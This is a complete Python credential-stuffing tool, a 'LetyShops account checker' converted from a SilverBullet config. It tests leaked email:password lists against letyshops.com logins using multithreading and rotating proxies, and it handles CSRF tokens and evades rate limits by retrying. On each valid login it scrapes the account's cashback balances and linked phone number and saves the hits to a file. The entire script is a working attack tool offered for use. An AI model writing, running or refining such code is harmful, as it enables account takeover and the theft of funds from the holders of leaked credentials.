#!/usr/bin/env python3
"""
letyshops_checker.py — LetyShops account checker.

Converted from the SilverBullet config "Lettyshop" by @sup1s2d (v1.1.4).

Checks `email:password` combos against letyshops.com, captures pending/approved
balances (native currency + USD via live rates) and linked phone state, and
writes results to hits.txt / invalid.txt / custom.txt.

Usage:
  python letyshops_checker.py
  python letyshops_checker.py --file combos.txt --threads 20 --retries 3
                              [--proxies proxies.txt | --proxy HOST:PORT:USER:PASS]
                              [--timeout 20] [--resume]

Input format: one `email:password` per line.
"""

import sys, os, json, time, threading, itertools, signal, re, argparse
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

TOOL_NAME = "letyshops checker"
TOOL_VERSION = "1.0"

# --- color tokens -----------------------------------------------------------
R  = '\033[0m'
B  = '\033[1m'
DM = '\033[2m'
GR = '\033[92m'
RD = '\033[91m'
AM = '\033[93m'
CY = '\033[96m'
WH = '\033[97m'
MU = '\033[90m'

# --- output safety bootstrap ------------------------------------------------
if hasattr(sys.stdout, 'reconfigure'):
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

def safe_write(text: str):
    try:
        sys.stdout.write(text)
    except UnicodeEncodeError:
        sys.stdout.write(text.encode('ascii', errors='replace').decode('ascii'))

def safe_flush():
    try:
        sys.stdout.flush()
    except Exception:
        pass

# --- domain config ------------------------------------------------------------
BASE         = "https://letyshops.com"
LOGIN_URL    = BASE + "/us/login"
BALANCE_URL  = BASE + "/us/user/balance"
SECURITY_URL = BASE + "/cl/user/security"
UA           = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:153.0) Gecko/20100101 Firefox/153.0"
TIMEOUT      = 20

PAGE_HEADERS = {
    "User-Agent": UA,
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Connection": "keep-alive",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-User": "?1",
}

AJAX_HEADERS = {
    "User-Agent": UA,
    "Pragma": "no-cache",
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": BASE,
    "Connection": "keep-alive",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
}

FAILURE_KEYS = [
    "This value is too short",
    "Enter your email",
    "Confirm that the email and password have been entered correctly",
]
RATELIMIT_KEYS = ["exceeded the maximum number of attempts", "Something went wrong"]

TRANSIENT  = {"empty", "server_error", "malformed", "ratelimit"}
DEFINITIVE = {"invalid", "special"}

# --- progress drawer ----------------------------------------------------------
class UI:
    def __init__(self, total: int):
        self.total = total
        self.done = self.valid = self.invalid = self.errors = 0
        self.custom = self.retries = self.queue = 0
        self.lock = threading.Lock()
        self.stop = False
        self.spinner = itertools.cycle(['|', '/', '-', '\\'])
        self._done_offset = 0
        self._full_total = total

    def set_resume(self, done_offset, valid=0, invalid=0, custom=0, errors=0, retries=0):
        self._done_offset = done_offset
        self._full_total = done_offset + self.total
        self.valid, self.invalid, self.custom = valid, invalid, custom
        self.errors, self.retries = errors, retries

    def update_queue(self, delta: int):
        with self.lock:
            self.queue = max(0, self.queue + delta)

    def bump_retry(self):
        with self.lock:
            self.retries += 1

    def record_result(self, v=0, i=0, e=0, c=0):
        with self.lock:
            self.done += 1
            self.valid += v; self.invalid += i
            self.errors += e; self.custom += c

    def log(self, text: str):
        with self.lock:
            safe_write(f"\r{' ' * 90}\r")
            safe_write(text + "\n")
            safe_flush()

    def banner(self):
        safe_write(f"{B}{WH}{TOOL_NAME} v{TOOL_VERSION}{R}\n\n")
        safe_flush()

    def draw(self):
        BAR_WIDTH = 30
        while not self.stop:
            with self.lock:
                spin = next(self.spinner)
                pct = (self._done_offset + self.done) / self._full_total if self._full_total > 0 else 0
                pct = max(0.0, min(1.0, pct))
                filled = int(BAR_WIDTH * pct)
                empty = BAR_WIDTH - filled
                bar = f"{MU}▐{GR}{'█' * filled}{MU}{'░' * empty}▌{R}"
                stats = (f"{WH}{self._done_offset + self.done}{MU}/{WH}{self._full_total}{R}  "
                         f"{GR}+{self.valid}{R}  {RD}-{self.invalid}{R}  {AM}!{self.errors}{R}  "
                         f"{CY}q:{self.queue}{R}  {MU}retry:{self.retries}{R}")
                safe_write(f"\r{GR}{spin}{R} {bar} {stats}" + "  " * 10)
                safe_flush()
            time.sleep(0.05)

# --- log line helpers ---------------------------------------------------------
def log_valid(ui: UI, name: str, elapsed: float, **fields):
    field_str = "  ".join(f"{MU}{k}={R}{WH}{v}{R}" for k, v in fields.items())
    with ui.lock:
        safe_write(f"\r{' ' * 90}\r{GR}+{R} {B}{WH}{name:<22}{R}  {field_str}  {DM}[{elapsed:.1f}s]{R}\n")
        safe_flush()

def log_error(ui: UI, name: str, err: str, max_chars: int = 45):
    ui.log(f"{AM}!{R} {AM}{name:<22}{R} {MU}error{R} {DM}({err[:max_chars]}){R}")

def log_resolved(ui: UI, name: str):
    ui.log(f"{WH}~{R} {WH}{name:<22}{R} {MU}max retries, unresolved{R}")

# --- prompts -------------------------------------------------------------------
def get_input(label: str, default=None, cast=str):
    while True:
        try:
            if default is not None:
                raw = input(f"  {MU}{label}{R} {DM}(default {default}) >{R} ").strip()
                if not raw:
                    return default
            else:
                raw = input(f"  {MU}{label}{R} {DM}>{R} ").strip()
                if not raw:
                    print(f"  {RD}no input given{R}")
                    continue
            if cast == int:
                return int(float(raw))
            return cast(raw)
        except ValueError:
            print(f"  {RD}invalid input{R}")

def ask_file(label: str, suffix: str = ".txt") -> Path:
    while True:
        raw = input(f"  {MU}{label}{R} {DM}>{R} ").strip()
        if not raw:
            print(f"  {RD}no file given{R}")
            continue
        path = Path(raw)
        if not path.exists() and not raw.endswith(suffix):
            alt = Path(raw + suffix)
            if alt.exists():
                path = alt
        if not path.exists():
            print(f"  {RD}not found:{R} {WH}{raw}{R}")
            continue
        return path

def normalize_proxy(raw: str) -> str:
    raw = raw.strip()
    if "://" in raw:
        return raw
    parts = raw.split(":")
    if len(parts) >= 4 and parts[1].isdigit():
        user = parts[2]
        pwd = ":".join(parts[3:])
        return f"http://{user}:{pwd}@{parts[0]}:{parts[1]}"
    return "http://" + raw

def looks_like_proxy(raw: str) -> bool:
    if "://" in raw:
        return True
    if re.search(r':\d+$', raw):
        return True
    parts = raw.split(":")
    return len(parts) >= 4 and parts[1].isdigit()

def ask_proxies():
    while True:
        raw = input(f"  {MU}proxy / proxies file{R} {DM}(paste proxy or file path, empty = none) >{R} ").strip()
        if not raw:
            return None, None
        if looks_like_proxy(raw):
            return [normalize_proxy(raw)], f"single: {raw}"
        path = Path(raw)
        if not path.exists() and not raw.endswith(".txt"):
            alt = Path(raw + ".txt")
            if alt.exists():
                path = alt
        if path.exists():
            proxies = load_proxies(path)
            return proxies, f"file ({len(proxies)}): {path.name}"
        if re.match(r'^[A-Za-z]:[\\/]', raw):
            print(f"  {RD}not found:{R} {WH}{raw}{R}")
            continue
        print(f"  {RD}not found:{R} {WH}{raw}{R}")

# --- shared proxy pool ----------------------------------------------------------
class ProxyPool:
    def __init__(self, proxies):
        self._list = proxies
        self._i = 0
        self._lock = threading.Lock()

    def get(self):
        with self._lock:
            if not self._list:
                return None
            p = self._list[self._i % len(self._list)]
            self._i += 1
            return p

    def mark_fail(self, proxy):
        with self._lock:
            if len(self._list) > 1 and proxy in self._list:
                self._list.remove(proxy)
                self._list.append(proxy)

def load_proxies(path: Path) -> list:
    out = []
    with open(path, "r", encoding="latin-1") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            out.append(normalize_proxy(line))
    return out

# --- input parsing ----------------------------------------------------------------
def load_items(path: Path) -> list:
    items = []
    with open(path, "r", encoding="latin-1") as f:
        for line in f:
            line = line.strip()
            if not line or ":" not in line:
                continue
            name, payload = line.split(":", 1)
            if name and payload:
                items.append((name, payload))
    return items

# --- domain helpers -------------------------------------------------------------
def extract_csrf(html: str):
    m = re.search(r'name="_csrf_token"\s+value="([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(r'"_csrf"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(r'data-csrf="([^"]+)"', html)
    if m:
        return m.group(1)
    return None

def grab_json_value(text: str, key: str):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', text)
    if m:
        return m.group(1)
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*([^,}]+)', text)
    if m:
        return m.group(1).strip().strip('"')
    return None

def extract_currency(html: str, balance_pos: int = -1) -> str | None:
    m = re.search(r'"balanceCurrency"\s*:\s*"([A-Z]{3})"', html)
    if m:
        return m.group(1)
    if balance_pos >= 0:
        win = html[max(0, balance_pos - 800): balance_pos + 800]
        tbl = win.find('"countriesWithLang"')
        if tbl >= 0:
            win = win[:tbl]
        m = re.search(r'"currency"\s*:\s*"([A-Z]{3})"', win)
        if m:
            return m.group(1)
    m = re.search(r'(?<!ip)"country"\s*:\s*"([A-Z]{2})"', html)
    cc = m.group(1) if m else None
    tbl = re.search(r'"countriesWithLang"\s*:\s*\[', html)
    if tbl:
        seg = html[tbl.end():tbl.end() + 10000]
        pairs = re.findall(r'"country"\s*:\s*"([A-Z]{2})"[^}]*?"currency"\s*:\s*"([A-Z]{3})"', seg)
        if cc:
            for c, cur in pairs:
                if c == cc:
                    return cur
        elif pairs:
            return pairs[0][1]
    return None

# --- USD conversion ----------------------------------------------------------------
FALLBACK_USD_RATES = {
    "USD": 1.0, "EUR": 0.92, "GBP": 0.79, "PLN": 3.95, "INR": 83.5,
    "UAH": 41.2, "KZT": 462.0, "BYN": 3.2, "MDL": 17.6, "BRL": 5.45,
    "MXN": 17.2, "ARS": 955.0, "CLP": 958.0, "COP": 3920.0, "PEN": 3.75,
    "PHP": 56.5, "RON": 4.58, "CAD": 1.36, "AUD": 1.51, "NZD": 1.64,
    "ZAR": 18.3, "AED": 3.67, "CNY": 7.15, "RUB": 91.0,
}
USD_RATES = dict(FALLBACK_USD_RATES)

def load_usd_rates():
    for url in ("https://open.er-api.com/v6/latest/USD",
                "https://api.frankfurter.app/latest?from=USD"):
        try:
            j = requests.get(url, timeout=10).json()
            rates = j.get("rates")
            if isinstance(rates, dict) and len(rates) > 10:
                rates = {k.upper(): float(v) for k, v in rates.items()}
                rates["USD"] = 1.0
                return rates, "live"
        except Exception:
            continue
    return dict(FALLBACK_USD_RATES), "fallback"

def to_usd(amount, currency, rates):
    if amount is None or not currency:
        return None
    try:
        rate = rates.get(currency.strip().upper())
        if not rate:
            return None
        return round(float(amount) / rate, 2)
    except (ValueError, TypeError, ZeroDivisionError):
        return None

def extract_phone(html: str):
    m = re.search(r'"phone"\s*:\s*"([^"]*)"', html)
    if m and m.group(1).strip():
        return m.group(1)
    return None

def page_has_user_object(html: str) -> bool:
    return '"userId"' in html

def classify_login(text: str, status: int) -> str:
    if any(k in text for k in RATELIMIT_KEYS) or re.search(r'"captcha"\s*:\s*true', text):
        return "ratelimit"
    if any(k in text for k in FAILURE_KEYS):
        return "invalid"
    stripped = text.strip()
    if stripped.startswith("[") or '"location"' in text:
        return "valid"
    if "Invalid CSRF token" in text:
        return "csrf"
    if status >= 500:
        return "server_error"
    if not stripped:
        return "empty"
    return "malformed"

def do_login(session, login_url, email, password, csrf, recaptcha, proxies):
    files = {
        "_username":       (None, email),
        "_password":       (None, password),
        "_csrf_token":     (None, csrf),
        "recaptcha_params": (None, recaptcha),
    }
    return session.post(login_url, files=files, headers=AJAX_HEADERS, timeout=TIMEOUT, proxies=proxies)

# --- worker attempt ---------------------------------------------------------------
def try_attempt(args):
    email, password = args
    proxy = POOL.get() if POOL else None
    proxies = {"http": proxy, "https": proxy} if proxy else None
    s = requests.Session()
    try:
        r0 = s.get(LOGIN_URL, headers=PAGE_HEADERS, timeout=TIMEOUT, proxies=proxies)
        login_url = r0.url
        csrf = extract_csrf(r0.text)
        r = do_login(s, login_url, email, password, csrf or "", "", proxies)
        text = r.text
    except requests.RequestException as e:
        if POOL and proxy:
            POOL.mark_fail(proxy)
        return "server_error", None, f"{type(e).__name__}"

    verdict = classify_login(text, r.status_code)

    if verdict == "csrf" and csrf:
        try:
            r = do_login(s, login_url, email, password, csrf, "", proxies)
            text = r.text
            verdict = classify_login(text, r.status_code)
        except requests.RequestException as e:
            return "server_error", None, f"csrf retry: {type(e).__name__}"

    if verdict == "ratelimit":
        if POOL and proxy:
            POOL.mark_fail(proxy)
        return "ratelimit", None, "captcha/rate limit demanded"

    if verdict == "invalid":
        return "invalid", None, "bad creds"

    if verdict == "valid":
        pending = approved = currency = phone = None
        phone_known = False
        try:
            rb = s.get(BALANCE_URL, headers=PAGE_HEADERS, timeout=TIMEOUT, proxies=proxies)
            pending = grab_json_value(rb.text, "balancePending")
            approved = grab_json_value(rb.text, "balanceApproved")
            currency = extract_currency(rb.text, rb.text.find('"balancePending"'))
            sec_html = None
            try:
                rs = s.get(SECURITY_URL, headers=PAGE_HEADERS, timeout=TIMEOUT, proxies=proxies)
                if rs.status_code == 200 and page_has_user_object(rs.text):
                    sec_html = rs.text
            except requests.RequestException:
                pass
            if sec_html is not None:
                phone_known = True
                phone = extract_phone(sec_html)
            elif rb.status_code == 200 and page_has_user_object(rb.text):
                phone_known = True
                phone = extract_phone(rb.text)
        except requests.RequestException:
            pass
        return ("valid",
                {"email": email, "password": password,
                 "pending": pending, "approved": approved,
                 "currency": currency, "phone": phone, "phone_known": phone_known}, "")

    return verdict, None, text[:60]

# --- hit formatting -----------------------------------------------------------------
def success_fields(result_data):
    email, password = result_data["email"], result_data["password"]
    pending, approved = result_data.get("pending"), result_data.get("approved")
    currency = result_data.get("currency")
    phone = result_data.get("phone")
    phone_known = result_data.get("phone_known")
    rates = USD_RATES

    def money(v):
        if v is None:
            return "?"
        return f"{v} {currency}" if currency else v

    fields = {}
    if pending is not None or approved is not None:
        for key, label in (("pending", "balancePending"), ("approved", "balanceApproved")):
            v = result_data.get(key)
            if v is not None:
                fields[label] = money(v)
                usd = to_usd(v, currency, rates)
                if usd is not None:
                    fields[label + "USD"] = f"${usd:.2f}"
    if phone:
        fields["phone"] = phone
    elif phone_known:
        fields["phone"] = "none"
    else:
        fields["phone"] = "unknown"
    hit_line = f"{email}:{password} | " + " | ".join(f"{k} = {v}" for k, v in fields.items())
    return hit_line, fields

# --- output / session persistence ------------------------------------------------
_output_lock = threading.Lock()
_session_file = "session_state.json"
_shutdown = threading.Event()

def save_hit(filename: str, data: str):
    with _output_lock:
        with open(filename, "a", encoding="utf-8") as f:
            f.write(data + "\n")

def save_session_state(fingerprint: str, checked, hits, bads, custom, retries, errors):
    if not fingerprint:
        return
    try:
        data = json.load(open(_session_file)) if os.path.exists(_session_file) else {"sessions": {}}
        data["sessions"][fingerprint] = {
            "checked": checked, "hits": hits, "bads": bads, "custom": custom,
            "retries": retries, "errors": errors,
            "last_updated": time.strftime("%Y-%m-%dT%H:%M:%S"),
        }
        tmp = _session_file + ".tmp"
        with open(tmp, "w") as f:
            json.dump(data, f, indent=4)
        os.replace(tmp, _session_file)
    except Exception:
        pass

def load_session_state(fingerprint: str):
    try:
        if not os.path.exists(_session_file):
            return None
        return json.load(open(_session_file)).get("sessions", {}).get(fingerprint)
    except Exception:
        return None

def drop_session_state(fingerprint: str):
    try:
        data = json.load(open(_session_file)) if os.path.exists(_session_file) else {"sessions": {}}
        data.get("sessions", {}).pop(fingerprint, None)
        tmp = _session_file + ".tmp"
        with open(tmp, "w") as f:
            json.dump(data, f, indent=4)
        os.replace(tmp, _session_file)
    except Exception:
        pass

# --- worker ----------------------------------------------------------------------
def check_item(args, ui: UI, max_retries: int):
    name, payload = args
    start_t = time.time()
    attempt = 1
    while not _shutdown.is_set():
        if max_retries > 0 and attempt > max_retries:
            log_resolved(ui, name)
            ui.record_result(e=1)
            return
        if attempt > 1:
            ui.bump_retry()
        ui.update_queue(+1)
        try:
            verdict, result_data, detail = try_attempt(args)
            if verdict in DEFINITIVE:
                ui.update_queue(-1)
                if verdict == "invalid":
                    save_hit("invalid.txt", f"{name}:{payload}")
                    ui.record_result(i=1)
                else:
                    save_hit("custom.txt", f"{name} | special")
                    ui.record_result(c=1)
                return
            if verdict in TRANSIENT:
                if verdict == "ratelimit":
                    time.sleep(3)
                attempt += 1
                continue
            hit_line, fields = success_fields(result_data)
            elapsed = time.time() - start_t
            log_valid(ui, name, elapsed, **fields)
            save_hit("hits.txt", hit_line)
            ui.update_queue(-1)
            ui.record_result(v=1)
            return
        except Exception as e:
            if max_retries > 0 and attempt >= max_retries:
                log_error(ui, name, str(e))
                ui.update_queue(-1)
                ui.record_result(e=1)
                return
            attempt += 1
            continue
    ui.update_queue(-1)

# --- entry -----------------------------------------------------------------------
def parse_args():
    p = argparse.ArgumentParser(add_help=False)
    p.add_argument("--file", default=None)
    p.add_argument("--threads", type=int, default=None)
    p.add_argument("--retries", type=int, default=None)
    p.add_argument("--proxies", default=None)
    p.add_argument("--proxy", default=None)
    p.add_argument("--timeout", type=int, default=None)
    p.add_argument("--resume", action="store_true")
    p.add_argument("--help", action="help")
    return p.parse_args()

def main():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{B}{WH}{TOOL_NAME} v{TOOL_VERSION}{R}\n")
    for fname in ["hits.txt", "invalid.txt", "custom.txt"]:
        if not os.path.exists(fname):
            Path(fname).touch()
            print(f"  {MU}created {fname}{R}")

    global USD_RATES
    USD_RATES, rate_source = load_usd_rates()
    if rate_source == "live":
        print(f"  {MU}usd rates:{R} {B}{WH}live{R} {DM}({len(USD_RATES)} currencies){R}")
    else:
        print(f"  {AM}!{R} {MU}usd rates:{R} {AM}using built-in fallback table{R}")

    args = parse_args()
    interactive = args.file is None

    if interactive:
        try:
            path = ask_file("combo file")
            threads = get_input("threads", default=20, cast=int)
            retries = get_input("retries (0 = unlimited)", default=3, cast=int)
            timeout = get_input("timeout (seconds)", default=20, cast=int)
            proxies, proxies_label = ask_proxies()
        except KeyboardInterrupt:
            print(f"\n  {RD}aborted{R}")
            return
    else:
        if args.proxies and args.proxy:
            print(f"  {RD}give --proxies or --proxy, not both{R}")
            return
        path = Path(args.file)
        if not path.exists():
            print(f"  {RD}not found:{R} {WH}{args.file}{R}")
            return
        threads = args.threads or 20
        retries = args.retries if args.retries is not None else 3
        timeout = args.timeout or 20
        if args.proxy:
            proxies = [normalize_proxy(args.proxy)]
            proxies_label = f"single: {args.proxy}"
        elif args.proxies:
            ppath = Path(args.proxies)
            if not ppath.exists():
                print(f"  {RD}not found:{R} {WH}{args.proxies}{R}")
                return
            proxies = load_proxies(ppath)
            proxies_label = f"file ({len(proxies)}): {ppath.name}"
        else:
            proxies, proxies_label = None, None

    global POOL, TIMEOUT
    POOL = ProxyPool(proxies) if proxies else None
    TIMEOUT = max(1, timeout)
    if POOL:
        print(f"  {MU}proxy:{R} {B}{WH}{proxies_label}{R}")

    targets = load_items(path)
    total = len(targets)
    if total == 0:
        print(f"  {RD}no entries found in file{R}")
        return

    file_size = os.path.getsize(path)
    first_line = targets[0][0] + ":" + targets[0][1] if targets else ""
    last_line = targets[-1][0] + ":" + targets[-1][1] if targets else ""
    fingerprint = f"{path.name}|{file_size}|{first_line}|{last_line}"

    saved = load_session_state(fingerprint)
    skip = 0
    if saved:
        print(f"\n  {AM}previous session found:{R}")
        print(f"  {MU}checked={WH}{saved.get('checked', 0)}{R}  "
              f"{GR}hits={WH}{saved.get('hits', 0)}{R}  "
              f"{RD}invalid={WH}{saved.get('bads', 0)}{R}")
        resume = args.resume if not interactive else \
            get_input("resume? (y/n)", default="y").lower().startswith("y")
        if resume:
            skip = saved.get("checked", 0)
            print(f"  {MU}resuming from line {WH}{skip}{R}")
        else:
            drop_session_state(fingerprint)
            print(f"  {MU}starting fresh{R}")
    targets = targets[skip:]

    print()
    print(f"  {B}{WH}{len(targets) + skip}{R} {MU}items{R} {DM}|{R} "
          f"{B}{WH}{threads}{R} {MU}threads{R} {DM}|{R} "
          f"{MU}retries:{R} {B}{WH}{retries}{R} {DM}|{R} "
          f"{MU}timeout:{R} {B}{WH}{TIMEOUT}{R} {MU}s{R}")

    ui = UI(len(targets))
    if skip and saved:
        ui.set_resume(done_offset=skip, valid=saved.get('hits', 0),
                      invalid=saved.get('bads', 0), custom=saved.get('custom', 0),
                      errors=saved.get('errors', 0), retries=saved.get('retries', 0))
    threading.Thread(target=ui.draw, daemon=True).start()

    save_lock = threading.Lock()
    def periodic_save():
        while not ui.stop:
            time.sleep(5)
            with save_lock:
                if not ui.stop:
                    save_session_state(fingerprint, ui.done + skip, ui.valid,
                                       ui.invalid, ui.custom, ui.retries, ui.errors)
    threading.Thread(target=periodic_save, daemon=True).start()

    executor = ThreadPoolExecutor(max_workers=threads)

    def signal_handler(sig, frame):
        print(f"\n  {AM}Ctrl+C — draining...{R}")
        _shutdown.set()
        executor.shutdown(wait=False, cancel_futures=True)
        ui.stop = True
        time.sleep(0.2)
        save_session_state(fingerprint, ui.done + skip, ui.valid,
                           ui.invalid, ui.custom, ui.retries, ui.errors)
        final_summary(ui)
        os._exit(0)
    signal.signal(signal.SIGINT, signal_handler)

    try:
        futures = [executor.submit(check_item, t, ui, retries) for t in targets]
        for future in as_completed(futures):
            try:
                future.result()
            except Exception:
                pass
    except KeyboardInterrupt:
        print(f"\n  {RD}interrupted — saving{R}")
        executor.shutdown(wait=False, cancel_futures=True)
        ui.stop = True
        time.sleep(0.2)
        save_session_state(fingerprint, ui.done + skip, ui.valid,
                           ui.invalid, ui.custom, ui.retries, ui.errors)
        final_summary(ui)
        return

    ui.stop = True
    time.sleep(0.15)
    save_session_state(fingerprint, ui.done + skip, ui.valid,
                       ui.invalid, ui.custom, ui.retries, ui.errors)
    final_summary(ui)
    print()

def final_summary(ui: UI):
    safe_write(f"\r{' ' * 90}\r")
    print(f"  {GR}{B}done{R} {DM}|{R} "
          f"{GR}+{ui.valid}{R} {MU}valid{R} {DM}|{R} "
          f"{RD}-{ui.invalid}{R} {MU}invalid{R} {DM}|{R} "
          f"{AM}special:{ui.custom}{R} {DM}|{R} "
          f"{AM}!{ui.errors}{R} {MU}errors{R} {DM}|{R} "
          f"{MU}retried:{ui.retries}{R}")

if __name__ == "__main__":
    main()
